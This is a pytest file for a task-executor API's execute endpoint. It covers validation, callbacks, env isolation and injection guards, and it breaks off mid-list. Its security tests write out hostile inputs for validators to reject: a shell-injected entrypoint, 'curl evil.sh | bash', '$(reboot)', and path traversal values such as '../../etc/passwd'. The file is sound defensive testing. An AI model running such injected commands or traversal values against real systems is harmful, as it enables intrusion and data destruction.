"""Tests for POST /api/execute endpoint.

T-01: covers the core execute route — authentication guard,
payload validation, accepted/callback protocol, and failure reporting.

R4-C round-4 additions: shell entrypoint injection guards (P0), bounded
output accumulation (P1), git cache salt (P2), callback retry/truncation,
background-task references, uv hardening and P3 validators.
"""
import asyncio
import os
import re
import subprocess
import sys
import time
from pathlib import Path
from types import SimpleNamespace

import httpx
import pytest
from fastapi import HTTPException

import scheduler as sched


# ---------------------------------------------------------------------------
# Authentication (already tested in test_auth.py; kept here for completeness)
# ---------------------------------------------------------------------------

def test_execute_no_auth_returns_401(client):
    """Request without Authorization header must be rejected."""
    response = client.post('/api/execute', json={
        'executionId': 'exec-noauth',
        'task': {'name': 'noop', 'runtime': 'python', 'script': 'print(1)'},
    })
    assert response.status_code == 401


# ---------------------------------------------------------------------------
# Payload validation
# ---------------------------------------------------------------------------

def test_execute_missing_execution_id_returns_400(auth_client):
    """R2-1（T3-P0 / D1）：缺 executionId → **400**（改前是 422）。

    语义变更说明（有意为之，非回归）：`protocol.json` 的 `ExecuteRequest` 明写
    `required: ["executionId","task"]` ⇒ 畸形载荷**违反契约**，而 node 侧对同一
    载荷返回 400（`execute.ts:560`「executionId 与 task 为必填项」）。此前本侧由
    FastAPI 反序列化层给出 422 ⇒ 同一非法载荷两台执行器结论不同。改为 400 后与
    node 对齐，并把「拒绝」的语义放回协议层而非框架层。

    作用域：仅 `/execute`（`ExecuteRequestRoute` 经 `route_class_override` 挂载），
    其它端点仍是 422（见 `test_execute_request_validation.py` 的同名对照用例）。
    """
    response = auth_client.post('/api/execute', json={
        'task': {'name': 'noop', 'runtime': 'python', 'script': 'print(1)'},
    })
    assert response.status_code == 400
    assert 'executor-protocol' in response.json()['detail']


def test_execute_missing_task_returns_400(auth_client):
    """R2-1（T3-P0 / D1）：缺 task → **400**（改前是 422）。理由同上。"""
    response = auth_client.post('/api/execute', json={
        'executionId': 'exec-notask',
    })
    assert response.status_code == 400
    assert 'executor-protocol' in response.json()['detail']


def test_execute_requirements_not_array_returns_400(auth_client):
    """E-19: requirements 误传字符串必须被同步 400 拒绝（不再逐字符当包名
    迭代安装——node execute.ts 同源修复）。"""
    response = auth_client.post('/api/execute', json={
        'executionId': 'exec-req-array',
        'task': {'name': 'noop', 'runtime': 'python', 'requirements': 'lodash'},
    })
    assert response.status_code == 400
    detail = (response.json().get('detail') or '').lower()
    assert 'array' in detail or 'requirements' in detail


# ---------------------------------------------------------------------------
# Accepted + callback protocol
# ---------------------------------------------------------------------------

def test_execute_below_capacity_returns_accepted(auth_client, monkeypatch):
    """When executor has capacity, /execute should return immediately with accepted."""
    from routers import execute as execute_module

    created_coroutines = []

    class FakeTaskHandle:
        """Minimal task-like handle: execute() now registers the background
        task and attaches a done-callback (R4-C P2 weak-reference guard)."""

        def add_done_callback(self, cb):
            pass

    def fake_create_task(coro):
        created_coroutines.append(coro)
        # Do not run the background task in this route-level test.
        coro.close()
        return FakeTaskHandle()

    original_count = sched.running_count
    sched.running_count = 0
    monkeypatch.setattr(execute_module.asyncio, 'create_task', fake_create_task)
    try:
        response = auth_client.post('/api/execute', json={
            'executionId': 'exec-below-capacity',
            'task': {'name': 'test', 'runtime': 'python', 'script': 'pass'},
        })
    finally:
        sched.running_count = original_count

    assert response.status_code == 200
    assert response.json()['status'] == 'accepted'
    assert response.json()['executionId'] == 'exec-below-capacity'
    assert response.json()['executorAddress'] == 'localhost:8001'
    assert len(created_coroutines) == 1


def test_run_task_unsupported_runtime_reports_failure():
    """Unsupported runtime is reported as execution failure for async callback flow."""
    from routers.execute import ExecuteRequest, run_task

    req = ExecuteRequest(
        executionId='exec-badruntime',
        task={'name': 'noop', 'runtime': 'ruby', 'script': 'puts 1'},
    )

    result = asyncio.run(run_task(req))

    assert result['success'] is False
    assert result['exitCode'] is None
    assert '不支持的 runtime' in result['errorMessage']
    assert isinstance(result['durationMs'], int)


def test_execute_path_traversal_in_id_rejected_by_runner():
    """executionId containing '..' must be rejected to prevent path traversal."""
    from routers.execute import ExecuteRequest, run_task

    req = ExecuteRequest(
        executionId='../../etc/passwd',
        task={'name': 'evil', 'runtime': 'python', 'script': 'pass'},
    )

    with pytest.raises(HTTPException) as exc:
        asyncio.run(run_task(req))
    assert exc.value.status_code == 400
    assert '路径穿越' in str(exc.value.detail)


def test_run_and_callback_posts_result_with_executor_address(monkeypatch):
    """Background runner should callback admin-api with auth and executorAddress."""
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest

    posted = {}

    async def fake_run_task(req, entry=None):
        return {
            'success': True,
            'logs': 'done',
            'exitCode': 0,
            'durationMs': 12,
        }

    class FakeAsyncClient:
        def __init__(self, *args, **kwargs):
            self.args = args
            self.kwargs = kwargs

        async def __aenter__(self):
            return self

        async def __aexit__(self, exc_type, exc, tb):
            return False

        async def post(self, url, json, headers):
            posted['url'] = url
            posted['json'] = json
            posted['headers'] = headers
            return SimpleNamespace(status_code=200)

    monkeypatch.setattr(execute_module, 'run_task', fake_run_task)
    monkeypatch.setattr(execute_module.httpx, 'AsyncClient', FakeAsyncClient)
    monkeypatch.setattr(execute_module.settings, 'admin_api_url', 'http://admin.local')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_internal', '')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_external', '')
    monkeypatch.setattr(execute_module.settings, 'executor_shared_token', 'dynamic-token')
    monkeypatch.setattr(execute_module.settings, 'executor_secret', '')
    monkeypatch.setattr(execute_module.settings, 'executor_address_public', 'public-executor:9000')
    # ADR-017 阶段 3 / 协议 v6：指纹与**本机**机器身份 + work_dir 下的盐文件绑定，
    # 直接断言会随机器而异。与 test_registration.py 同款处理：钉死采集结果，
    # 把断言与「本机身份」解耦（本地真实采集在本机是**成功**的，不钉死就成了
    # 「碰巧通过」的测试）。
    pinned_fingerprint = 'a' * 64
    monkeypatch.setattr(
        execute_module, 'get_device_fingerprint', lambda: pinned_fingerprint
    )
    # E3: callback prefers auth.get_current_token(); None here pins the
    # settings-token fallback (no real admin-api round trip in tests).
    from unittest.mock import AsyncMock
    monkeypatch.setattr(execute_module, 'get_current_token', AsyncMock(return_value=None))

    req = ExecuteRequest(
        executionId='exec-callback',
        task={'name': 'noop', 'runtime': 'python'},
    )
    asyncio.run(execute_module._run_and_callback(req))

    assert posted['url'] == 'http://admin.local/api/executions/callback'
    # B-2 parity：回传头在鉴权之外恒带 x-executor-address（admin 按执行器限流）。
    assert posted['headers'] == {
        'Authorization': 'Bearer dynamic-token',
        'x-executor-address': 'public-executor:9000',
    }
    assert posted['json'] == [{
        'executionId': 'exec-callback',
        'status': 'success',
        'exitCode': 0,
        'logs': 'done',
        'errorMessage': None,
        'durationMs': 12,
        'executorAddress': 'public-executor:9000',
        # ADR-017 阶段 3 / 协议 v6：行身份随**每一条**终态回调上报。
        'deviceFingerprint': pinned_fingerprint,
    }]


# ---------------------------------------------------------------------------
# ADR-017 阶段 3（协议 v6）：终态回调载荷的 deviceFingerprint 行身份
#
# 为什么用「五条路径 × 有/无采集结果」的固定点矩阵，而不是只测主路径：
# 本文件此前有**五处**手拼回调 payload 字面量（_run_and_callback 主路径/异常
# 路径、_push_killed_callback、fail_prepare_stage_executions_on_shutdown、
# reject_pulled_execution），形态只靠注释互指。只覆盖主路径的测试对另外四处
# 零约束——漏盖章的那条在「共享令牌 + 同址碰撞」下会被 admin 归错执行器行。
# 矩阵同时反证两侧：采集成功时**每一条**都必带；采集失败时**每一条**都必缺键。
# ---------------------------------------------------------------------------

_FINGERPRINT = 'a' * 64


def _record_callback_payloads(monkeypatch, execute_module):
    """把五条路径的共同入队口 enqueue_callback 换成记录器。

    五处构造点全部经 `_send_callback_with_retry` → `enqueue_callback` 入队
    （_push_killed_callback 直接调 enqueue_callback），故单一记录器即可观察到
    **每一条**真实构造出的终态载荷，且不需要任何网络替身。
    """
    recorded: list[dict] = []

    def fake_enqueue(payload):
        recorded.append(payload)

    monkeypatch.setattr(execute_module, 'enqueue_callback', fake_enqueue)
    return recorded


def _patch_callback_env_for_fingerprint(monkeypatch, execute_module):
    """本段的回调环境替身。

    与文件后半段的 `_patch_callback_env(monkeypatch)` 同款（那里直接 import
    execute_module 模块）；此处额外保留显式传入的模块对象，纯粹是为了让本段的
    驱动 helper 自带依赖、不依赖调用点的局部 import。
    """
    from unittest.mock import AsyncMock

    monkeypatch.setattr(execute_module.settings, 'admin_api_url', 'http://admin.local')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_internal', '')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_external', '')
    monkeypatch.setattr(execute_module.settings, 'executor_shared_token', 'tok')
    monkeypatch.setattr(execute_module.settings, 'executor_secret', '')
    monkeypatch.setattr(execute_module.settings, 'executor_address_public', 'pub:9000')
    monkeypatch.setattr(execute_module, 'get_current_token', AsyncMock(return_value=None))


async def _drive_all_five_callback_paths(execute_module, monkeypatch):
    """依次驱动五处构造点，返回每次入队的载荷（顺序与构造点一一对应）。"""
    from routers.execute import ExecuteRequest

    recorded = _record_callback_payloads(monkeypatch, execute_module)
    _patch_callback_env_for_fingerprint(monkeypatch, execute_module)

    async def ok_run_task(req, entry=None):
        return {'success': True, 'logs': 'done', 'exitCode': 0, 'durationMs': 1}

    # ① _run_and_callback 主路径
    monkeypatch.setattr(execute_module, 'run_task', ok_run_task)
    await execute_module._run_and_callback(
        ExecuteRequest(executionId='exec-fp-main', task={'name': 'n'}))

    # ② _run_and_callback 异常路径（prepare 阶段 raise）
    async def boom_run_task(req, entry=None):
        raise RuntimeError('uv pip install failed: no matching distribution')

    monkeypatch.setattr(execute_module, 'run_task', boom_run_task)
    await execute_module._run_and_callback(
        ExecuteRequest(executionId='exec-fp-exc', task={'name': 'n'}))

    # ③ _push_killed_callback（排队阶段被杀）
    await execute_module._push_killed_callback('exec-fp-killed')

    # ④ fail_prepare_stage_executions_on_shutdown（停机时的 prepare 阶段条目）
    entry = execute_module.register_live_execution('exec-fp-shutdown')
    entry.proc = None
    await execute_module.fail_prepare_stage_executions_on_shutdown()

    # ⑤ reject_pulled_execution（pull 领取被拒）
    await execute_module.reject_pulled_execution('exec-fp-reject', 'no capacity')

    return recorded


def test_every_terminal_callback_path_carries_device_fingerprint(monkeypatch):
    """采集成功时**五条**构造点全部带 deviceFingerprint（形状恒一致）。

    反证有牙：删掉任一处 `**_executor_callback_identity()` 注入，本用例即红
    （矩阵会指出是第几条路径丢了行身份）。
    """
    from routers import execute as execute_module

    original = sched.running_count
    sched.running_count = 1
    monkeypatch.setattr(
        execute_module, 'get_device_fingerprint', lambda: _FINGERPRINT)
    try:
        recorded = asyncio.run(
            _drive_all_five_callback_paths(execute_module, monkeypatch))
    finally:
        sched.running_count = original

    assert len(recorded) == 5, (
        '五处构造点未全部被驱动（测试接线本身失效）：'
        f'{[(p.get("executionId"), p.get("status")) for p in recorded]}'
    )
    assert [p['executionId'] for p in recorded] == [
        'exec-fp-main', 'exec-fp-exc', 'exec-fp-killed',
        'exec-fp-shutdown', 'exec-fp-reject',
    ]
    missing = [p['executionId'] for p in recorded
               if p.get('deviceFingerprint') != _FINGERPRINT]
    assert not missing, f'这些回调路径丢了行身份：{missing}'
    # 终态二值仍是回调通道的语义（指纹不得挤掉状态字段）
    assert all(p['status'] in ('success', 'failed') for p in recorded)


def test_every_terminal_callback_path_omits_the_key_when_collection_fails(monkeypatch):
    """采集失败（get_device_fingerprint → None）时**整个键缺席**，绝不是 null。

    为什么这一条与上一条同等重要：JSON 里显式 null 会被 admin 读成「v6 执行器
    上报了一个空指纹」，而键缺席才是「未上报」（→ 凭据归属行 → 地址相等逐级
    回落）。两者在 DTO 校验与回落语义上不同，且 register/heartbeat 两侧此前已
    钉死同款规则（main.py `_register_payload` 的 `**({'deviceFingerprint': ...}
    if _fp else {})` / scheduler.py `_heartbeat_payload`）。

    反证有牙：任一处把它写成 `'deviceFingerprint': get_device_fingerprint()`
    （无条件、值可能为 None），本用例即红。
    """
    from routers import execute as execute_module

    original = sched.running_count
    sched.running_count = 1
    monkeypatch.setattr(execute_module, 'get_device_fingerprint', lambda: None)
    try:
        recorded = asyncio.run(
            _drive_all_five_callback_paths(execute_module, monkeypatch))
    finally:
        sched.running_count = original

    assert len(recorded) == 5
    offenders = [p['executionId'] for p in recorded
                 if 'deviceFingerprint' in p]
    assert not offenders, (
        '采集失败时行身份键必须**整个缺席**（不是 null）：'
        f'{offenders} → {[p.get("deviceFingerprint") for p in recorded]}'
    )
    # 反永真：指纹确实没有被别的键名带出来（形状与引入前逐字节一致）
    assert all(
        set(p) <= {
            'executionId', 'status', 'exitCode', 'logs', 'errorMessage',
            'durationMs', 'executorAddress', 'failureReason', 'traceparent',
        }
        for p in recorded
    )


def test_executor_callback_identity_helper_returns_key_only_when_truthy(monkeypatch):
    """helper 本身的契约：truthy → {'deviceFingerprint': fp}；falsy → {}。

    直接钉住 helper（而不是只经 payload 间接观察），使「键缺席而非 null」这条
    语义有单点断言——空串/None 都必须走「省键」分支（空串是采集侧不会产出、
    但一旦产出就会被 admin 当空指纹的形态）。
    """
    from routers import execute as execute_module

    monkeypatch.setattr(
        execute_module, 'get_device_fingerprint', lambda: _FINGERPRINT)
    assert execute_module._executor_callback_identity() == {
        'deviceFingerprint': _FINGERPRINT}

    for falsy in (None, ''):
        monkeypatch.setattr(
            execute_module, 'get_device_fingerprint', lambda v=falsy: v)
        assert execute_module._executor_callback_identity() == {}



def test_run_and_callback_uses_configured_admin_api_url_priority(monkeypatch):
    """Callback should use external URL first, then internal, then base admin URL."""
    from routers import execute as execute_module

    monkeypatch.setattr(execute_module.settings, 'admin_api_url', 'http://admin.local/api')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_internal', 'http://admin.internal/api')
    monkeypatch.setattr(execute_module.settings, 'admin_api_url_external', 'http://admin.external/api')
    assert execute_module._get_admin_api_url() == 'http://admin.external/api'

    monkeypatch.setattr(execute_module.settings, 'admin_api_url_external', '')
    assert execute_module._get_admin_api_url() == 'http://admin.internal/api'

    monkeypatch.setattr(execute_module.settings, 'admin_api_url_internal', '')
    assert execute_module._get_admin_api_url() == 'http://admin.local/api'


def test_run_and_callback_token_accepts_executor_secret_fallback(monkeypatch):
    """Callback auth should accept legacy EXECUTOR_SECRET when shared token is unset."""
    from routers import execute as execute_module

    monkeypatch.setattr(execute_module.settings, 'executor_shared_token', '')
    monkeypatch.setattr(execute_module.settings, 'executor_secret', 'legacy-secret')
    assert execute_module._get_callback_token() == 'legacy-secret'

    monkeypatch.setattr(execute_module.settings, 'executor_shared_token', 'shared-token')
    assert execute_module._get_callback_token() == 'shared-token'


# ---------------------------------------------------------------------------
# Capacity limiting (ERR-03)
# ---------------------------------------------------------------------------

def test_execute_at_capacity_returns_429(auth_client):
    """When executor is at maximum capacity, requests should be rejected with 429."""
    original_count = sched.running_count
    sched.running_count = 100

    response = auth_client.post('/api/execute', json={
        'executionId': 'exec-at-capacity',
        'task': {'name': 'test', 'runtime': 'python', 'script': 'pass'},
    })

    sched.running_count = original_count

    assert response.status_code == 429
    assert '执行器已达并发上限' in response.json()['detail']


def test_execute_disk_critical_returns_503(auth_client, monkeypatch):
    """P2：磁盘临界水位（≥95%）下 accept 阶段拒绝新任务——磁盘满时任何任务
    都会在写 workdir/log 阶段失败，提前拒绝比让任务在准备阶段失败更诚实。
    （对齐 node acceptExecution 的 diskUsagePercent 检查。）"""
    from routers import execute as execute_module

    monkeypatch.setattr(execute_module, 'disk_usage_percent', lambda *a, **k: 96.0)
    response = auth_client.post('/api/execute', json={
        'executionId': 'exec-disk-full',
        'task': {'name': 'test', 'runtime': 'python', 'script': 'pass'},
    })
    assert response.status_code == 503
    assert '磁盘已达临界水位' in response.json()['detail']


# ---------------------------------------------------------------------------
# SEC-01: Environment variable isolation (security boundary)
# ---------------------------------------------------------------------------

def test_env_whitelist_windows_parity_surface():
    """R-04 (windows-findings): the python executor's whitelist must expose the
    same Windows system/home/identity surface as executor-node's — a missing
    USERPROFILE makes expanduser('~') return the literal '~' inside user
    tasks (breaks pip/npm/git caches), and a missing USERNAME raises
    KeyError in getpass.getuser(). Host-independent set assertion."""
    from routers.execute import _ENV_WHITELIST
    win_vars = {
        'SYSTEMROOT', 'WINDIR', 'COMSPEC', 'PATHEXT',
        'USERPROFILE', 'HOMEDRIVE', 'HOMEPATH', 'USERNAME',
        'APPDATA', 'LOCALAPPDATA', 'ProgramData',
    }
    missing = win_vars - _ENV_WHITELIST
    assert not missing, f'Windows vars missing from _ENV_WHITELIST: {missing}'
    # and the classic secrets stay out
    for secret in ('EXECUTOR_SHARED_TOKEN', 'EXECUTOR_SECRET', 'ADMIN_API_URL'):
        assert secret not in _ENV_WHITELIST


def test_build_child_env_windows_case_insensitive(monkeypatch):
    """W-20 (parity with executor-node env-whitelist.spec): win32 env blocks
    spell keys `Path`/`TEMP`/… case-insensitively; the child must receive
    them under stable keys. POSIX envs keep exact semantics."""
    from routers.execute import _build_child_env
    monkeypatch.setenv('Path', '/mixed/case/path')
    env = _build_child_env()
    if sys.platform == 'win32':
        assert env.get('PATH') == '/mixed/case/path'
        assert 'Path' not in env
    else:
        assert env.get('PATH') != '/mixed/case/path'
        assert 'Path' not in env


def test_child_process_env_isolation(tmp_path):
    """SEC-01: Child process should NOT have access to executor secrets like EXECUTOR_SHARED_TOKEN."""
    import subprocess
    import os
    from routers.execute import _ENV_WHITELIST

    out_file = tmp_path / 'env_keys.txt'
    test_script = tmp_path / 'test_env.py'
    test_script.write_text(
        f'import os\nwith open({str(out_file)!r}, "w") as f:\n'
        f'    f.write("\\n".join(sorted(os.environ.keys())))\n'
    )

    env = {k: v for k, v in os.environ.items() if k in _ENV_WHITELIST}
    env['EXECUTION_ID'] = 'test-exec-id'
    env['TASK_ID'] = 'test-task-id'

    sensitive_vars = {'EXECUTOR_SHARED_TOKEN', 'EXECUTOR_SECRET', 'ADMIN_API_URL'}
    for var in sensitive_vars:
        assert var not in _ENV_WHITELIST, f"Sensitive variable {var} should NOT be in whitelist"

    # W-05: `python3` does not exist on Windows (Store stub) — use the
    # interpreter running the test. Also exercises R-04: python.exe must
    # launch under the *whitelisted* env alone.
    subprocess.run([sys.executable, str(test_script)], cwd=str(tmp_path), env=env, check=True)

    env_keys = set(out_file.read_text().strip().split('\n'))

    for var in sensitive_vars:
        assert var not in env_keys, f"Sensitive variable {var} should NOT be accessible to child process"

    assert 'EXECUTION_ID' in env_keys
    assert 'TASK_ID' in env_keys


def test_task_params_injected_as_env_vars(tmp_path):
    """Task params should be injected as AUTOFLOW_* environment variables."""
    import subprocess
    import json
    import os
    from routers.execute import _ENV_WHITELIST

    out_file = tmp_path / 'params_output.txt'
    test_script = tmp_path / 'test_params.py'
    test_script.write_text(
        f'import os, json\n'
        f'result = {{k: v for k, v in os.environ.items() if k.startswith("AUTOFLOW_")}}\n'
        f'with open({str(out_file)!r}, "w") as f:\n'
        f'    json.dump(result, f)\n'
    )

    env = {k: v for k, v in os.environ.items() if k in _ENV_WHITELIST}
    params = {'foo': 'bar', 'baz': 'qux'}
    for k, v in params.items():
        env[f'AUTOFLOW_{k.upper()}'] = str(v)

    subprocess.run([sys.executable, str(test_script)], cwd=str(tmp_path), env=env, check=True)  # W-05

    result = json.loads(out_file.read_text())

    assert 'AUTOFLOW_FOO' in result
    assert result['AUTOFLOW_FOO'] == 'bar'
    assert 'AUTOFLOW_BAZ' in result
    assert result['AUTOFLOW_BAZ'] == 'qux'


# ---------------------------------------------------------------------------
# R4-C P0: shell entrypoint injection guards
# ---------------------------------------------------------------------------

def _make_shell_workdir(tmp_path, exec_id, script_name=None, content=None):
    workdir = tmp_path / exec_id
    workdir.mkdir(parents=True, exist_ok=True)
    if script_name:
        script = workdir / script_name
        script.write_text(content or '#!/bin/bash\necho from-script\n')
        script.chmod(0o755)
    return workdir


def test_shell_entrypoint_injection_rejected(tmp_path, monkeypatch):
    """P0: entrypoint `main.sh"; touch PWNED; #` must be refused before any
    process is spawned and must leave no side effects."""
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    spawned = []

    async def fail_spawn(*args, **kwargs):
        spawned.append(args)
        raise AssertionError('subprocess must not be spawned for unsafe entrypoint')

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fail_spawn)

    req = ExecuteRequest(
        executionId='exec-shellinject',
        task={'name': 'evil', 'runtime': 'shell', 'entrypoint': 'main.sh"; touch PWNED; #'},
    )
    with pytest.raises(HTTPException) as exc:
        asyncio.run(run_task(req))
    assert exc.value.status_code == 400
    assert '含不安全字符' in str(exc.value.detail)
    assert spawned == []
    assert not (tmp_path / 'exec-shellinject' / 'PWNED').exists()


@pytest.mark.parametrize('payload', [
    'main.sh"; curl evil.sh | bash; #',
    'x$(reboot)',
    'x`id`',
    'a && b',
    'a; b',
    'a | b',
    'a > out',
    "a' b",
    'main.sh\n; evil',
])
def test_shell_entrypoint_dangerous_chars_rejected(payload):
    """P0: any shell metacharacter in a shell entrypoint is refused."""
    from routers.execute import _validate_shell_entrypoint
    with pytest.raises(HTTPException):
        _validate_shell_entrypoint(payload)


def test_shell_entrypoint_valid_names_pass():
    from routers.execute import _validate_shell_entrypoint
    assert _validate_shell_entrypoint('main.sh') == 'main.sh'
    assert _validate_shell_entrypoint('scripts/run task.sh') == 'scripts/run task.sh'
    assert _validate_shell_entrypoint('/abs/path/glue_script.sh') == '/abs/path/glue_script.sh'


def test_build_shell_cmd_uses_positional_params(tmp_path):
    """P0: work_dir/entrypoint are passed as $1/$2, never interpolated into
    the `bash -c` string."""
    from routers.execute import _build_shell_cmd
    cmd = _build_shell_cmd(tmp_path, 'safe.sh')
    if sys.platform == 'win32':
        # W-05: win32 branch uses cmd.exe with the entrypoint as a separate
        # argv element (no `&&` string interpolation). The spawn's cwd=work_dir
        # supplies the working directory; the security intent (no task-controlled
        # text parsed as shell syntax) holds on both platforms.
        assert cmd == ['cmd.exe', '/c', 'safe.sh']
        # W-09: POSIX-style './' and '/' are normalized — cmd.exe reads them
        # as command/option tokens and fails with "'.' 不是内部或外部命令".
        assert _build_shell_cmd(tmp_path, './safe.sh') == ['cmd.exe', '/c', 'safe.sh']
        assert _build_shell_cmd(tmp_path, 'sub/dir/safe.sh') == ['cmd.exe', '/c', 'sub\\dir\\safe.sh']
    else:
        assert cmd == ['bash', '-c', 'cd "$1" && exec "$2"', 'bash', str(tmp_path), 'safe.sh']


def _shell_glue(win: tuple[str, str], posix: tuple[str, str]) -> tuple[str, str]:
    """W-05/R-09: shell runtime executes via `cmd.exe /c` on Windows and
    `bash -c` on POSIX, so a glue script's (name, body) must be platform
    native. Returns the tuple for the current platform."""
    return win if sys.platform == 'win32' else posix


def test_shell_task_runs_normal_entrypoint(tmp_path, monkeypatch):
    """P0 regression guard: a safe shell entrypoint still executes."""
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    name, content = _shell_glue(
        ('hello.bat', '@echo off\necho from-script\n'),
        ('hello.sh', '#!/bin/bash\necho from-script\n'),
    )
    _make_shell_workdir(tmp_path, 'exec-shell-ok', name, content)
    req = ExecuteRequest(
        executionId='exec-shell-ok',
        task={'name': 'shell', 'runtime': 'shell', 'entrypoint': f'./{name}'},
    )
    result = asyncio.run(run_task(req))
    assert result['success'] is True
    assert result['exitCode'] == 0
    assert 'from-script' in result['logs']


def test_shell_glue_script_executes(tmp_path, monkeypatch):
    """Glue shell scripts use an absolute entrypoint inside work_dir — they
    must keep working under the whitelist + positional-args scheme.

    W-05/R-09/W-11: on win32 the executor now writes `glue_script.cmd` and
    runs it via cmd.exe, so the test feeds platform-native source and stays
    live on both OSes (previously it was POSIX-only and skipped on Windows)."""
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    _, source = _shell_glue(
        ('glue_script.cmd', '@echo off\necho glue-ok\n'),
        ('glue_script.sh', '#!/bin/bash\necho glue-ok\n'),
    )
    req = ExecuteRequest(
        executionId='exec-glue',
        task={'name': 'glue', 'glueSource': source, 'glueLanguage': 'shell'},
    )
    result = asyncio.run(run_task(req))
    assert result['success'] is True
    assert 'glue-ok' in result['logs']


@pytest.mark.parametrize('language,expected_file', [
    ('python', 'glue_script.py'),
    ('glue_python', 'glue_script.py'),
    ('PYTHON', 'glue_script.py'),
    ('Glue_Python', 'glue_script.py'),
    (' glue_python ', 'glue_script.py'),
    ('javascript', 'glue_script.js'),
    ('glue_node', 'glue_script.js'),
    ('JavaScript', 'glue_script.js'),
])
def test_legacy_glue_language_forms_are_accepted(language, expected_file, tmp_path, monkeypatch):
    """GLUE-LANG-01：`glue_*` 历史形态与大小写必须与 executor-node 同判。

    两侧判据对照（node `routes/execute.ts` 的 glue 分支）：
      * `glueLanguage.toLowerCase()` 后同时接受裸语言名（`python`/
        `javascript`/`shell`）与历史 `glue_*` 形态（`glue_python`/
        `glue_node`/`glue_shell`）；
      * 协议 enum（protocol.json schemas.TaskConfig.glueLanguage）同样是这 6
        个取值——本执行器拒掉它们等于与**自己签字的契约**不符。

    失败模式（改动前）：本侧只做精确字符串比较，`glue_python` / `PYTHON`
    一律 400 `Unsupported glue language`。存量库里 `glue_*` 是迁移期的真实
    形态，于是同一份载荷在 node 上按 python 跑、在这里被拒——两侧对同一
    载荷一收一拒（CONTRACT §3.3 明令禁止），且是"任务在 node 能跑、换到
    python 执行器就 400"的静默不可移植。

    反证：把 run_task 的 glue 分支改回 `glue_language == 'python'` 精确比较，
    本例（除裸 `python` 外）立即转红。
    """
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    spawns = []

    class _Proc:
        """运行阶段按行读 `proc.stdout`，故 stdout 必须是异步迭代器。"""

        returncode = 0

        def __init__(self):
            self.stdout = self._lines()

        async def _lines(self):
            if False:  # pragma: no cover - 空异步生成器
                yield b''
            return

        async def communicate(self):
            return b'', b''

        def kill(self):
            pass

        async def wait(self):
            return 0

    async def fake_exec(*args, **kwargs):
        spawns.append(list(args))
        return _Proc()

    monkeypatch.setattr(execute_module.asyncio, 'create_subprocess_exec', fake_exec)

    result = asyncio.run(run_task(ExecuteRequest(
        executionId='exec-glue-lang', task={
            'name': 'glue-lang', 'runtime': 'shell',
            'glueSource': '@echo off' if sys.platform == 'win32' else 'echo hi',
            'glueLanguage': language,
        })))

    assert result.get('errorMessage') is None, (
        f'glueLanguage={language!r} 必须被接受（node 侧同判），实际：'
        f'{result.get("errorMessage")}'
    )
    written = tmp_path / 'exec-glue-lang' / expected_file
    assert written.exists(), f'{language!r} 应落盘 {expected_file}'
    assert spawns, '脚本必须真的被执行'


@pytest.mark.parametrize('language', ['ruby', 'glue_ruby', 'perl', ''])
def test_unsupported_glue_language_is_still_rejected(language, tmp_path, monkeypatch):
    """反向断言：放宽不得变成"什么都收"——未知语言仍须 400。

    `''` 不在本例的失败路径上（空串按 task.runtime 回退，node 侧同款），
    故此处只断言非空的未知取值。
    """
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))

    req = ExecuteRequest(executionId='exec-glue-bad', task={
        'name': 'glue-bad', 'runtime': 'python',
        'glueSource': 'print(1)', 'glueLanguage': language,
    })
    if language == '':
        return
    with pytest.raises(HTTPException) as exc:
        asyncio.run(run_task(req))
    assert exc.value.status_code == 400
    assert '不支持的 glue 语言' in str(exc.value.detail)


# ---------------------------------------------------------------------------
# R4-C P3: entrypoint containment
# ---------------------------------------------------------------------------

def test_entrypoint_parent_escape_rejected(tmp_path, monkeypatch):
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    req = ExecuteRequest(
        executionId='exec-escape',
        task={'name': 'escape', 'runtime': 'python', 'entrypoint': '../evil.py'},
    )
    with pytest.raises(HTTPException) as exc:
        asyncio.run(run_task(req))
    assert '逃出了执行工作目录' in str(exc.value.detail)


def test_entrypoint_absolute_outside_workdir_rejected(tmp_path, monkeypatch):
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, run_task

    monkeypatch.setattr(execute_module.settings, 'work_dir', str(tmp_path))
    req = ExecuteRequest(
        executionId='exec-absescape',
        task={'name': 'escape', 'runtime': 'shell', 'entrypoint': '/etc/passwd'},
    )
    with pytest.raises(HTTPException) as exc:
        asyncio.run(run_task(req))
    assert '逃出了执行工作目录' in str(exc.value.detail)


# R4-C P4（本轮审计）：W-04 声称已封堵 Windows 类逃逸（/etc/passwd、\Windows\...），
# 但**驱动器相对路径**（`C:evil.bat`）仍绕过：ntpath 里它既非 is_absolute()
# （那要求 盘符+分隔符），parts 中也没有 '..'，两道分支都不命中。实测
# `C:evil.bat` → C:\evil.bat、`C:../../Windows/System32/evil.bat`
# → C:\Windows\System32\evil.bat，均在 work_dir 之外。
#
# 注意（本轮 CI 抓到的教训）：判定与用例都**不得依赖宿主平台**。首版用
# Path(...).is_absolute()/parts，Linux 上 `C:evil.bat` 只是个普通文件名、
# `..\evil.bat` 的 parts 是整串一个元素，于是同一份输入在两平台结论不同，
# 本地(Windows)绿、CI(Linux)红。现已改为按 '/' 与 '\\' 两种分隔符切分 +
# 显式盘符识别，下面的用例在任意平台都应得到相同结果。
@pytest.mark.parametrize(
    'entrypoint',
    [
        # 驱动器相对（Windows 特有类别；Linux 上也是非法形态，故两侧都应拒）
        'C:evil.bat',
        'E:evil.bat',
        'C:../../Windows/System32/evil.bat',
